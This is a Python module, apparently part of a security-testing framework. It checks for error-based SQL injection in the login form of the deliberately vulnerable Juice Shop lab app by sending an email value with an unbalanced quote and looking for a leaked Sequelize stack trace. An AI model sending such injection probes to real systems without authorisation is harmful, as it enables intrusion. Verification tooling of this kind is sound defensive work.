"""Error-based SQL injection in Juice Shop's own login form (not DVWA).

New, standalone file, same timeboxed-check purpose as `xss_reflected_juice_shop.py`. Juice
Shop's `/rest/user/login` concatenates the `email` field into a raw SQLite query via Sequelize
(its classic, documented "Login Admin"/"Login Bender" SQLi). Confirmed live before writing this
module:

    {"email": "test'test", "password": "x"}  -> HTTP 500, body contains a raw Sequelize/SQLite
                                                 stack trace ("sequelize/lib/dialects/sqlite/...")
    {"email": "nonexistent@test.local", "password": "x"}  -> HTTP 401, generic JSON error only

An unbalanced quote breaks the query's own SQL syntax and the server discloses the resulting
database error verbatim (a real information leak, not a guess) -- a textbook error-based signal,
distinct from the boolean/time-based ones in the sibling modules here.
"""

from red.adapters.http import HttpResult, HttpTool
from red.lab import JUICE_SHOP
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.boolean_diff import BooleanDiffOracle

LOGIN_PATH = "/rest/user/login"
BROKEN_EMAIL = "test'test"
VALID_SYNTAX_EMAIL = "nonexistent@test.local"
_ERROR_MARKER = "sequelize"


def _login(http: HttpTool, base_url: str, email: str) -> HttpResult:
    return http.request("POST", base_url.rstrip("/") + LOGIN_PATH, json={"email": email, "password": "x"})


def _has_raw_db_error(result: HttpResult) -> object:
    return result.status == 500 and _ERROR_MARKER in result.text.lower()


def judge(broken_result: HttpResult, valid_result: HttpResult) -> tuple:
    """Pure decision: a test can drive it with fixed responses, no network."""
    return BooleanDiffOracle(
        broken_result, valid_result, signal=_has_raw_db_error,
        requests=[
            {"method": "POST", "path": LOGIN_PATH, "note": f"email={BROKEN_EMAIL!r} (unbalanced quote)"},
            {"method": "POST", "path": LOGIN_PATH, "note": f"email={VALID_SYNTAX_EMAIL!r} (valid syntax, wrong user)"},
        ],
    ).judge()


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="Error-based SQL injection in Juice Shop's login email field",
        cwe_id="CWE-89",
        stride_category="Tampering",
        mitre_technique_id="T1190",
        target=url,
        severity="critical",
    )


def run(http: HttpTool, *, base_url: str = JUICE_SHOP) -> VerifiedFinding | None:
    url = base_url.rstrip("/") + LOGIN_PATH
    broken_result = _login(http, base_url, BROKEN_EMAIL)
    valid_result = _login(http, base_url, VALID_SYNTAX_EMAIL)
    verdict, proof = judge(broken_result, valid_result)
    return keep(_candidate(url), verdict, proof)
